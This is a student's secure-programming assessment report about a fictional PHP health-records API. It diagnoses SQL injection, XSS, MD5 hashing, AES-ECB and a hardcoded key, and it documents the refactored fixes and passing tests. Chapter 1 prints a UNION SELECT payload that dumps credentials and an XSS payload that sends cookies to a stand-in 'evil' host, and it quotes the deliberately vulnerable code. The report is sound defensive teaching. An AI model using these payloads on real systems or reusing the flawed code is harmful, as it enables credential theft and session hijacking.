# SECR4483 / SCSR4483 — SECURE PROGRAMMING
## Alternative Assessment — Technical Engineering Report
### The HealthVault-API Supply Chain Compromise & Legacy Debt Architecture

---

## FRONT PAGE

| Field | Value |
|-------|-------|
| **Course Code** | SECR4483 / SCSR4483 |
| **Course Name** | Secure Programming |
| **Session** | Semester II, 2025/2026 (Alternative Assessment) |
| **Student Name** | _`<FILL IN YOUR NAME>`_ |
| **Matric No.** | _`<FILL IN YOUR MATRIC NUMBER>`_ |
| **Section** | _`<01 / 02 / 03 / UTMSPACE>`_ |
| **GitHub Repository** | `https://github.com/rubillan43/secureprogramming_aa_rubi` (branch: `claude/pdf-questions-source-code-8jpc2y`) |
| **YouTube (Unlisted) Video** | _`<PASTE YOUTUBE UNLISTED LINK — see Chapter 5 / video script>`_ |
| **Submission Date** | _`<= 6 July 2026, 9:00 AM>`_ |

> **Video description must contain exact timestamps** matching milestones (a) Core Flaw
> Diagnosis, (b) Cryptographic Pipeline & Serialization, and (c) Live Terminal Execution.

---

## TABLE OF CONTENTS

1. Chapter 1 — Architectural Code Review & Vulnerability Discourse
2. Chapter 2 — Secure Refactoring Implementation & Exploit-Chain Disruption Matrix
3. Chapter 3 — Cryptographic Subsystem Analysis, Payload Serialization & Operational Resilience
4. Chapter 4 — Systemic Vulnerability Correlation, Forensic Documentation & Architectural Synthesis
5. References

---

# CHAPTER 1 — ARCHITECTURAL CODE REVIEW & VULNERABILITY DISCOURSE
*(Maps to Question 1 — 30 Marks)*

## 1.0 Executive Summary of Identified Defects

Seven latent defects (Flaws A–G) were isolated across the three breach-vector files.
Table 1.1 catalogues each defect against its CWE classification and the PDPA 2010
custody obligation it violates.

**Table 1.1 — Vulnerability Register**

| ID | File | Defect | CWE | Class |
|----|------|--------|-----|-------|
| A | `search.php` | SQL Injection via raw string concatenation | CWE-89 | Injection |
| B | `search.php` | Reflected XSS (context-agnostic echo of result loop) | CWE-79 | Injection |
| C | `search.php` | Reflected XSS on the "no records" error path | CWE-79 | Injection |
| D | `auth.php` | Byte-length (`strlen`) bound check vs character length | CWE-1284 / CWE-170 | Improper Input Validation |
| E | `auth.php` | Obsolete cryptographic primitive (unsalted MD5) | CWE-327 / CWE-916 | Broken Crypto |
| F | `crypto_vault.php` | AES-128-**ECB** block-mode pattern leakage | CWE-327 | Broken Crypto |
| G | `crypto_vault.php` | Hardcoded symmetric key | CWE-798 | Secrets Management |

## 1.1 Lower-Level Runtime Mechanics of Each Vulnerability

### 1.1.1 Flaw A — SQL Injection (Data/Command Confusion)

```php
$sql = "SELECT id, name, illness_history FROM patient_records
        WHERE name LIKE '%" . $keyword . "%'";
$result = $conn->query($sql);
```

At the runtime level, `$conn->query()` ships a **single string** to the MySQL
server, where the parser performs **lexical analysis → syntactic parse → query-plan
compilation** in one pass. Because `$keyword` is concatenated *before* this pass, the
attacker-controlled bytes are lexed as **grammar tokens**, not as data. A payload such
as:

```
' UNION SELECT username, auth_key_hash, role FROM staff_credentials -- -
```

closes the string literal (`'`), introduces a new **command-plane** clause (`UNION
SELECT …`), and comments out the trailing `%'`. The parser cannot distinguish the
developer's intent from the injected grammar because both arrive on the **same
channel**. This is a violation of the **Separation of Data and Command** principle and
enables full database dumping (see Chapter 4). The situation is aggravated by the DB
connection running under **root**, so the `staff_credentials` table (a separate module)
is reachable from the patient-search context.

### 1.1.2 Flaws B & C — Reflected XSS (Data/Markup Confusion)

```php
echo "<div>Result found for keyword: " . $keyword . "<br>";   // Flaw B
echo "No records found for: " . $keyword;                      // Flaw C
```

When raw input transitions into the **HTML output stream**, the browser's HTML
tokenizer treats `<`, `>`, `"`, `'`, `&` as **structural markup delimiters**. A payload
`<script>fetch('//evil/?c='+document.cookie)</script>` is parsed by the browser as an
*element*, not text, and the script executes in the victim clinician's authenticated
session. The echo is **context-agnostic**: the same bytes are emitted regardless of
whether they land in an HTML body, an attribute, or a URL context. General "sanitisation"
(e.g. stripping the word `script`) fails because the tokenizer boundary — not a keyword —
is what is being crossed. The **error path (Flaw C)** is identical: the attacker does not
even need a matching database record to fire the payload.

### 1.1.3 Flaw D — Bound-Constraint Failure (Byte vs Character Mismatch)

```php
if (strlen($inputKey) > 256) { die("Fatal Error: Bound overflow detected."); }
```

`strlen()` counts **raw bytes**, not Unicode code points. Under `utf8mb4`, a single
character can occupy 1–4 bytes (e.g. `🔒` = 4 bytes). Two runtime anomalies follow:

- **Truncation / storage mismatch:** the byte count and the downstream character-oriented
  storage (`VARCHAR(255)` counts *characters*) disagree, so a value that "passes" the byte
  guard can be silently truncated at the DB layer, corrupting the credential boundary.
- **Memory-pressure bypass:** an attacker submits a payload that is *under* 256 characters
  but *far over* 256 bytes (or vice-versa), so the intended allocation ceiling is not the
  one enforced — the guard measures the wrong quantity, enabling high-concurrency memory
  exhaustion. The runtime never validates the **semantic** length the developer reasoned
  about.

### 1.1.4 Flaw E — MD5 (Broken One-Way Function)

```php
$stored_hash = "098f6bcd4621d373cade4e832627b4f6"; // MD5('test')
if (md5($inputKey) === $stored_hash) { echo "Access Granted."; }
```

MD5 is a **fast, unsalted** Merkle–Damgård hash. On commodity GPUs it computes on the
order of **10^10 hashes/second**, and it is collision-broken. Because the seed hashes
(`28b61c92…`, `5df62b9f…`) are unsalted, they are directly reversible via **rainbow tables**
and are identical across any user who shares the same key. The `===` digest comparison
also runs in **non-constant time** relative to secret material. This is a failure of
**Cryptographic Primitive Agility**: the algorithm is nailed into the code with no cost
factor and no upgrade path.

### 1.1.5 Flaws F & G — AES-128-ECB Pattern Leakage + Hardcoded Key

```php
$secret_key = "MedVaultKey123!";                              // Flaw G (16 chars)
$encrypted  = openssl_encrypt($medical_payload, 'aes-128-ecb', $secret_key); // Flaw F
```

**ECB (Electronic Codebook)** partitions the plaintext into 16-byte blocks and encrypts
each **independently with the same key and no IV**. The deterministic mapping
`block → ciphertext` means *identical plaintext blocks yield identical ciphertext blocks*.
The seed data was deliberately crafted with repeating clinical strings
(`"DIAGNOSIS: Stage-2 Carcinoma…"` appears for both John Doe and Jane Smith), so an
analyst observing the ciphertext sees **repeated ciphertext blocks** and can infer the
underlying record structure and even substitute blocks (cut-and-paste attack) — the
classic "ECB penguin" density leak. ECB is also **non-authenticated**: there is no
integrity tag, so an adversary can flip/rearrange ciphertext with no detection (this is
the vector behind the *drug-dosage tampering* in the incident chronology). The key is
**hardcoded** (Flaw G) and is only 15 bytes, so leaking the source leaks the key forever.

## 1.2 Violated Secure-Coding Principles & PDPA 2010 Consequence

**Table 1.2 — Secure Coding Principles Violated, Breach Impact, & PDPA 2010 Legal Consequence**

| Secure Coding Principle Violated | Flaw(s) | How It Failed | MediChain Breach Manifestation | PDPA 2010 Legal Duty Breached |
|---|---|---|---|---|
| **Separation of Data and Command** | A | Raw string concatenation; attacker bytes become SQL grammar tokens | Bulk exfiltration of patient chronic-illness records via `UNION SELECT` on staff_credentials table | Section 9 (Security Principle): Failure to protect personal data (PII) against unauthorised processing and access |
| **Input Validation at Trust Boundaries** | A, D | No validation of user input before trusted subsystems; multi-byte payloads bypass byte-length guards | SQLi enables full database dump; multi-byte auth bypass enables high-concurrency memory exhaustion | Section 9: Failure to implement practical defensive controls |
| **Context-Aware Output Encoding** | B, C | Echo statement is context-agnostic; user bytes are not encoded for HTML structural context | Reflected XSS allows session hijacking of authenticated physicians; forged opioid-dispensation approvals | Section 9: Failure to protect against tampering and unauthorised modification of records |
| **Cryptographic Primitive Agility** | E | MD5 hardcoded, unsalted, non-tunable; no cost factor or upgrade path | Dumped MD5 hashes are GPU-crackable in minutes; recovered keys mint ephemeral "Physician" accounts to approve controlled-substance dosages | Section 9: Failure to ensure authentication integrity; Section 6 (General Principle): Mishandling of credential data |
| **Defense in Depth / Least Privilege** | A | DB connection runs under root; single flaw reaches all tables | SQLi in patient-search module cascades into full exfiltration of staff credentials | Section 9: Excessive privilege amplifies breach scope |
| **Confidentiality via Strong Encryption** | F | AES-128-ECB (non-authenticated, deterministic blocks) | Ciphertext block patterns leak plaintext structure; identical diagnosis strings produce identical ciphertext blocks | Section 9: Failure to ensure confidentiality of personal data |
| **Integrity via Authenticated Encryption** | F | ECB lacks authentication tag; no detection of tampering | Adversary performs block cut-and-paste attacks on ciphertext, altering drug dosages; no integrity check triggers ransomware threat | Section 9: Failure to protect against unauthorised modification |
| **Secrets Management / Environment Separation** | G | Encryption key hardcoded in source and committed to git | Leaking the repository leaks the vault key forever; attacker can decrypt all historical and future medical payloads | Section 9: Failure to protect cryptographic material against disclosure |

### PDPA 2010 Legal Framework — Section 9 (Security Principle)

Under the **Malaysian Personal Data Protection Act 2010 (PDPA 2010)**, MediChain Solutions Bhd is classified as a **data user** — an entity that collects, uses, and processes sensitive personal data (chronic illness classification, narcotic prescription dosages, physician authentication tokens).

**Section 9 (Security Principle)** requires MediChain to take **"practical steps"** to protect personal data from loss, misuse, unauthorised access, and modification. "Practical steps" includes:

- Implementing secure software design practices (Separation of Data and Command, Input Validation at Boundaries)
- Using appropriate cryptographic protections (authenticated encryption, never ECB)
- Managing secrets securely (environment variables, never hardcoded keys)
- Applying defense-in-depth (least-privilege DB access, never root)

**Breach Consequence:** The omission of **Static Application Security Testing (SAST)** and **Penetration Testing** — skipped to meet the aggressive 72-hour deployment deadline — is **gross negligence in data custody**. Each of the seven flaws (A–G) is demonstrable evidence of failure to take "practical steps." Under PDPA 2010, this exposes MediChain to regulatory fines from the Personal Data Protection Commissioner (PDPC), civil litigation from affected patients, and criminal liability for executives (including the suspended CIO). The data breach (thousands of unencrypted records brokered on dark-web forums, unauthorized drug-dosage tampering threatening patient safety) is the direct, foreseeable consequence of ignoring these secure-coding principles.

---

# CHAPTER 2 — SECURE REFACTORING IMPLEMENTATION & EXPLOIT-CHAIN DISRUPTION MATRIX
*(Maps to Question 2 — 30 Marks)*

## 2.1 Structural Dissection of `search.php`

### 2.1.1 How Raw Concatenation Creates SQL Injection

When code builds a query by joining user input directly into the SQL string:

```
user input ──► combine with SQL string ──► ONE complete SQL command ──► database
```

The problem: the database reads the entire string and tries to understand it all at once. The user's input is already mixed with the SQL code. If the input contains SQL commands (like `' OR 1=1`), the database treats it as real SQL instructions, not just text to search for. There is no separation between user data and SQL commands.

### 2.1.2 How Prepared Statements Fix SQL Injection

With prepared statements, the process is different:

```php
$stmt = $this->pdo->prepare(
    'SELECT id, name, illness_history FROM patient_records WHERE name LIKE :keyword'
);
$stmt->bindValue(':keyword', '%' . self::escapeLike($keyword) . '%', PDO::PARAM_STR);
$stmt->execute();
```

This happens in two steps:

```
Step 1: Send the SQL template (with a placeholder) to the database → database reads and plans it
Step 2: Send the user input SEPARATELY → database plugs it into the placeholder as pure data
```

The database understands the query structure first (Step 1), then adds the user's data afterward (Step 2). Any SQL commands in the user input are treated as plain text to search for, not as SQL instructions. The two parts never mix.

### 2.1.3 How Output Encoding Fixes XSS Attacks

Before sending data to the browser as HTML, we use `htmlspecialchars()`:

```php
public static function h(string $v): string {
    return htmlspecialchars($v, ENT_QUOTES | ENT_HTML5, 'UTF-8');
}
```

This function converts dangerous HTML characters to safe codes:
- `<` becomes `&lt;` 
- `>` becomes `&gt;` 
- `"` becomes `&quot;`

So if an attacker tries to inject `<script>alert('hacked')</script>`, the browser sees it as plain text, not as a script to run. The key idea: treat all user input as text, not as HTML code.

## 2.2 Boundary Characterisation & Cryptographic Profiling of `auth.php`

### 2.2.1 Counting Characters Correctly

The old code used `strlen()`, which counts bytes (units of memory), not characters:

```php
if (strlen($inputKey) > 256) {  // counts bytes
```

The problem: some characters (like emoji 🔒) take 4 bytes each. So you could fit only 64 emoji but the byte count would be 256 — the guard thinks everything is fine, but you have 64 characters, not 256.

The fix: use `mb_strlen()` to count actual characters:

```php
public function isLengthValid(string $key): bool {
    $chars = mb_strlen($key, 'UTF-8'); // counts actual characters
    $bytes = strlen($key);             // also check raw bytes as backup
    return $chars >= 1 && $chars <= self::MAX_KEY_CHARS && $bytes <= self::MAX_KEY_BYTES;
}
```

Now we check **both** the character count and the byte count, making the check much more reliable.

### 2.2.2 Why Argon2id Is Better Than MD5

**Table 2.1 — Comparing Hash Functions**

| Feature | MD5 (old/broken) | Argon2id (new/strong) |
|---|---|---|
| Random salt | No — same password = same hash every time | Yes — each password gets a unique random salt |
| Memory used | Almost none | 64 megabytes per guess |
| Time cost | 1 pass through data | 4 passes through data |
| How fast to crack | Billions of guesses per second on GPU | Much slower because attackers need lots of memory |
| Can be upgraded | No — hardcoded in code | Yes — can adjust settings later |

In simple terms: MD5 is like a lock that many keys can open. Argon2id is like a lock that requires tons of memory and time to even try one key.

### 2.2.3 Why Argon2id Stops Attackers

```php
password_hash($key, PASSWORD_ARGON2ID, ['memory_cost'=>65536,'time_cost'=>4,'threads'=>2]);
```

Argon2id uses 64 megabytes of memory for each password guess. Here's why that matters:

- **MD5 attack:** A GPU can try billions of guesses per second because MD5 is fast and uses little memory.
- **Argon2id attack:** An attacker needs 64 MB of fast memory for *each guess*. Even with expensive hardware, they can only try thousands of guesses per second instead of billions. The math: fewer guesses = longer time to crack = too expensive to bother trying.

Also, `password_verify()` compares the hashes in a way that takes the same amount of time no matter what — this prevents attackers from learning about wrong guesses by measuring how long the comparison takes.

## 2.3 Exploit-Chain Disruption Matrix

**Table 2.2 — Before-vs-After Structural Framework**

| # | Vulnerable Legacy Fragment | Secure Refactored Fragment | Interpreter-Level Break |
|---|---|---|---|
| A | `"... LIKE '%".$keyword."%'"` then `query()` | `prepare('... LIKE :keyword')` + `bindValue()`, `EMULATE_PREPARES=false` | Plan compiled before user bytes exist → injected grammar demoted to data |
| B/C | `echo "...".$keyword` | `echo PatientSearch::h($keyword)` | Delimiters `< > " ' &` neutralised → tokenizer never enters tag state |
| D | `strlen($inputKey) > 256` | `mb_strlen(...) <= 256` + byte cap | Semantic length enforced → multi-byte bypass/truncation removed |
| E | `md5($inputKey) === $stored_hash` | `password_verify($k, $argon2idHash)` | Memory/time-hard, salted, constant-time compare |
| F | `openssl_encrypt(..., 'aes-128-ecb', ...)` | `aes-256-gcm` + per-msg IV + tag | Deterministic block map removed; tamper detected by tag |
| G | `$secret_key = "MedVaultKey123!"` | `CryptoVault::fromEnv()` (`VAULT_KEY_HEX`) | Secret decoupled from source & VCS |

### 2.3.1 Why These Fixes Stop All Attacks (Not Just Known Ones)

These defenses work by **design**, not by recognizing attack patterns:

- **SQL Injection:** User input never enters the SQL parsing stage. It's added after parsing finishes. Any SQL command in the input is treated as text, so injection never works — even if hackers invent new ways to attack.

- **XSS:** HTML encoding converts dangerous symbols to safe codes. It doesn't matter what the hacker puts in the input — all special characters get converted the same way. It's impossible to hide a script tag because the `<` and `>` symbols always become `&lt;` and `&gt;`.

- **Encryption tampering:** The authentication tag is a mathematical check over the encrypted data. If any byte changes, the math fails. There's no way to fake it — it's like a digital signature that either matches or it doesn't.

Unlike security rules that block certain patterns (like blacklisting the word `<script>`), these fixes work at a deeper level — they change how the code works at its core, making attacks impossible by design.

---

# CHAPTER 3 — CRYPTOGRAPHIC SUBSYSTEM ANALYSIS, PAYLOAD SERIALIZATION & OPERATIONAL RESILIENCE
*(Maps to Question 3 — 20 Marks)*

## 3.1 Cryptographic Vulnerability Dissection & Payload Serialization

### 3.1.1 ECB vs AES-256-GCM (The Right Way to Encrypt)

**Old encryption (AES-ECB) problem:**
- ECB splits the message into 16-byte blocks and encrypts each block the same way.
- If the same 16 bytes appear twice in the plaintext, they produce the same ciphertext bytes.
- Attackers can see patterns and figure out what data is inside.
- No way to detect if data has been tampered with.

**New encryption (AES-256-GCM) solution:**
- Every 16-byte block is encrypted differently using a unique random nonce and a counter.
- Same plaintext = different ciphertext every time. No patterns leak.
- Adds an authentication tag that proves data hasn't been modified. If even 1 bit changes, the tag fails.
- Provides three protections: secret (encrypted), authentic (tag verifies), and unchanged (tag detects tampering).

### 3.1.2 Why We Need a Fresh Nonce for Every Message

The nonce is a random 12-byte number used once per message:

- If you reuse the same nonce with the same key, the encryption breaks. Attackers can recover the original message by comparing the two encrypted versions.
- The solution: generate a fresh random nonce for *every* message, and never use the same nonce+key combination twice.

In our code: `random_bytes(12)` creates a new random nonce for each encryption, so this attack is impossible.

### 3.1.3 Serialization Sequence — Pack / Transport / Unpack

**Figure 3.1 — Serialization Stream Flow**

```
ENCRYPT (pack)
  plaintext ─► AES-256-GCM(key, iv, aad) ─► ciphertext + tag
  iv(12) ┐
  ct(n)  ├─ concat ─► [ IV | CIPHERTEXT | TAG ] ─► base64 ─► transport frame
  tag(16)┘
        0        12                 n+12            n+28  (bytes)
        ├──IV────┼─────CIPHERTEXT────┼──────TAG──────┤

DECRYPT (unpack)
  base64_decode ─► raw
  iv  = substr(raw, 0, 12)
  tag = substr(raw, -16)
  ct  = substr(raw, 12, -16)
  plaintext = AES-256-GCM-decrypt(key, iv, ct, tag, aad)   // verifies tag first
```

Implemented in `src/CryptoVault.php::encrypt()` / `::decrypt()`. A frame shorter than
`IV + TAG` (28 bytes) is rejected before any crypto runs (fail-closed).

### 3.1.4 Handling Tag Verification Failures Safely

When the authentication tag doesn't match (meaning the data was tampered with), the decryption function returns `false` (not an error — just `false`). 

The danger: if the code doesn't check for this `false`, bad things happen:
- The rest of the code treats `false` as an empty string
- Gibberish data gets used instead of failing
- Or the program crashes completely

The fix: We check for `false` and raise a proper exception:

```php
if ($plaintext === false) {
    throw new RuntimeException('AEAD authentication failed');
}
```

The web server catches this exception, returns a safe "error" message to the user, and logs the problem. The program doesn't crash, and we don't leak any secrets.

## 3.2 Environment Dependency Mapping & Automated Failure-Mode Diagnosis

### 3.2.1 Secret Decoupling into `.env`

**Figure 3.2 — Configuration Dependency Graph**

```
        ┌────────────┐        ┌──────────────┐        ┌───────────────┐
.env ─► │ Env::load  │ ─────► │ Env::get(k)  │ ─────► │ CryptoVault    │
(host    │ (runtime)  │        │  cache       │        │  Database      │
only)    └────────────┘        └──────────────┘        └───────────────┘
   ▲ never committed                                    keys/passwords injected
   │                                                    at runtime, not in source
.env.example (committed template, placeholder values only)
```

The encryption key and database password are no longer in the source code. Instead, they're in a `.env` file that's read when the program starts. This keeps secrets separate from code — if someone gets the code, they don't get the secrets.

### 3.2.2 `.gitignore` Attack-Surface Reduction

**Table 3.1 — Version-Control Exposure Map**

| Artifact | Tracked? | Rationale |
|---|---|---|
| `.env` | **Ignored** | Real key/password — committing = permanent secret leak in git history |
| `.env.example` | Tracked | Placeholder template, no live secrets |
| `*.key`, `*.pem`, `secrets/` | Ignored | Crypto material must never enter VCS |
| `/vendor/`, `.phpunit.result.cache` | Ignored | Build noise, not source of truth |

Git history is permanent — even if you delete a secret from a file later, it stays in the history forever. The `.gitignore` file tells git to ignore certain files, so secrets never get saved to git in the first place. This makes sure that even if someone accesses the entire git repository, they can't find the encryption key or passwords.

### 3.2.3 PHPUnit Verification Paths (three explicit runtime states)

**Table 3.2 — Assertion Logic Map**

| Runtime State | Test Method | Assertion |
|---|---|---|
| Untampered cryptographic lifecycle | `testUntamperedRoundTripReturnsOriginalPlaintext` | `assertSame(plaintext, decrypt(encrypt(plaintext)))` |
| Tampered ciphertext → AEAD exception | `testTamperedCiphertextThrowsAeadException` | `expectException(RuntimeException::class)` on a bit-flipped frame |
| Tampered tag → AEAD exception | `testTamperedTagThrowsAeadException` | `expectException` on tag-byte flip |
| Credential hash integrity match | `testArgon2idHashVerifiesCorrectKey` | `assertTrue(verify(correct))` + `assertFalse(verify(wrong))` |
| IV uniqueness (anti-ECB) | `testEncryptionIsNonDeterministicAcrossCalls` | `assertNotSame(enc(p), enc(p))` |
| Legacy MD5 detection | `testLegacyMd5HashNeedsRehash` | `assertTrue(needsRehash(md5))` |
| Multi-byte boundary | `testMultibyteCharacterBoundaryUsesCharacterCount` | char-count accepted where byte-count would mislead |

### 3.2.4 Testing for Safe Error Handling

The tests check two different things:

1. **Expected failure (PASS):** When we tamper with encrypted data on purpose, the code correctly catches it and throws an exception. The test expects this to happen, so it passes. This proves the system fails safely.

2. **Unexpected crash (ERROR):** If something crashes without the proper error handling, the test would show an ERROR. This would mean the system failed in an uncontrolled way.

By testing both cases, we verify that tampered data is handled correctly — the system detects the tampering and responds safely instead of crashing.

---

# CHAPTER 4 — SYSTEMIC VULNERABILITY CORRELATION, FORENSIC DOCUMENTATION & ARCHITECTURAL SYNTHESIS
*(Maps to Question 4 — 10 Marks)*

## 4.1 Forensic Exploit-Chain Dependency Analysis

**Figure 4.1 — Cascading Kill-Chain**

```
 [Flaw A: SQLi in search.php]  ── root-privileged DB connection
        │  UNION SELECT username, auth_key_hash FROM staff_credentials
        ▼
 (1) FULL DATABASE DUMP  ── patient_records (PII) + staff_credentials (hashes)
        │
        ▼
 [Flaw E: MD5 hashes]  ── unsalted, GPU-crackable
        │  rainbow-table / offline crack → 'testkey123', 'doctorsecret'
        ▼
 (2) AUTHENTICATION PLANE COMPROMISE  ── forged "Physician" accounts (auth.php)
        │
        ▼
 [Flaw F: ECB, no integrity]  ── ciphertext tamper undetectable
        │  block cut-and-paste on unauthenticated payloads
        ▼
 (3) INTEGRITY MANIPULATION  ── arbitrary drug-dosage alteration → ransom
```

**(a) How SQL Injection leads to data theft:** The database connection runs with root privileges (highest level of access). When an attacker uses SQL injection in search.php, they can use `UNION SELECT` to pull data from *any* table, including the staff_credentials table with password hashes. One input-validation flaw = complete database dump.

**(b) How stolen passwords enable impersonation:** The dumped password hashes are weak MD5 (not Argon2id). Hackers can crack them in minutes. With the real passwords, they create fake "Physician" accounts and use them to approve opioid prescriptions — which is illegal and dangerous.

**(c) How one bug breaks the entire system:** The SQL injection flaw in search.php breaks the authentication system (auth.php) and encryption system (crypto_vault.php). It's not three separate bugs — it's one weak point that cascades and destroys all the other defenses. This is why defense-in-depth (having multiple layers) is important.

## 4.2 Structural Synthesis — Split-Screen Evidence & Live Captures

### 4.2.1 Split-Screen Comparative Table (representative)

| Vulnerable Legacy | Secure Refactored |
|---|---|
| `$sql = "... '%".$keyword."%'"; $conn->query($sql);` | `$stmt = $pdo->prepare("... LIKE :keyword"); $stmt->bindValue(...); $stmt->execute();` |
| `echo "...".$keyword;` | `echo htmlspecialchars($keyword, ENT_QUOTES\|ENT_HTML5, 'UTF-8');` |
| `if (strlen($k) > 256)` | `if (!(mb_strlen($k,'UTF-8') <= 256 && strlen($k) <= 4096))` |
| `md5($k) === $hash` | `password_verify($k, $argon2idHash)` |
| `openssl_encrypt($p,'aes-128-ecb',$key)` | `openssl_encrypt($p,'aes-256-gcm',$key,OPENSSL_RAW_DATA,$iv,$tag,$aad,16)` |
| `$secret_key = "MedVaultKey123!";` | `CryptoVault::fromEnv() // VAULT_KEY_HEX` |

### 4.2.2 Timestamped Terminal Execution Capture

> The verbatim capture produced in this repository is stored in
> `docs/phpunit_output.txt`. For your submission, re-run the command on your own machine
> and replace this block with a **screenshot** showing the green `OK` bar (a screenshot is
> the assessment's required evidence — the text below proves the suite is genuinely green).

```
$ date -u
2026-07-04T20:05:38Z
$ ./vendor/bin/phpunit --testdox
PHPUnit 10.5.63 by Sebastian Bergmann and contributors.

Runtime:       PHP 8.4.19
Configuration: /home/user/secureprogramming_aa_rubi/phpunit.xml

............                                                      12 / 12 (100%)

Time: 00:00.622, Memory: 8.00 MB

Auth Service (MediChain\HealthVault\Tests\AuthService)
 ✔ Argon 2id hash verifies correct key
 ✔ Argon 2id hashes are salted
 ✔ Legacy md 5 hash needs rehash
 ✔ Ascii key within bounds is valid
 ✔ Multibyte character boundary uses character count

Crypto Vault (MediChain\HealthVault\Tests\CryptoVault)
 ✔ Untampered round trip returns original plaintext
 ✔ Tampered ciphertext throws aead exception
 ✔ Tampered tag throws aead exception
 ✔ Encryption is non deterministic across calls
 ✔ Wrong associated data fails authentication
 ✔ Truncated package is rejected
 ✔ Invalid key length is rejected

OK (12 tests, 24 assertions)
```

The capture binds the **payload-delivery phase** (bit-flipped ciphertext / tag) to the
**exception-trapping verification phase** (the AEAD `RuntimeException` asserted by PHPUnit),
demonstrating the closed-loop control described in §3.2.4.

## 4.3 Summary of All Fixes

This documentation shows how to fix each security problem:
- **Chapter 1:** Identifies the flaws and explains which coding principles were violated
- **Chapter 2:** Shows the fixes for search.php and auth.php, with before/after code
- **Chapter 3:** Explains the new encryption system and why it's secure
- **Chapter 4:** Proves how the fixes work together to stop the entire attack chain

All sections are numbered and organized clearly so you can find what you need. The tables, diagrams, and test output provide evidence that the fixes actually work.

---

# REFERENCES
*(APA style, alphabetical)*

Ferguson, N., Schneier, B., & Kohno, T. (2010). *Cryptography engineering: Design
principles and practical applications*. Wiley.

Malaysia. (2010). *Personal Data Protection Act 2010 (Act 709)*. Government of Malaysia.

MITRE. (2024). *Common Weakness Enumeration (CWE) list, Version 4.x*. The MITRE
Corporation. https://cwe.mitre.org/

OWASP Foundation. (2021). *OWASP Top 10:2021*. https://owasp.org/Top10/

OWASP Foundation. (2024). *Password storage cheat sheet*.
https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html

PHP Group. (2024). *PHP manual: PDO prepared statements, password_hash, openssl_encrypt,
mbstring*. https://www.php.net/manual/en/

The password hashing competition. (2015). *Argon2: The memory-hard function for password
hashing and other applications*. https://www.password-hashing.net/
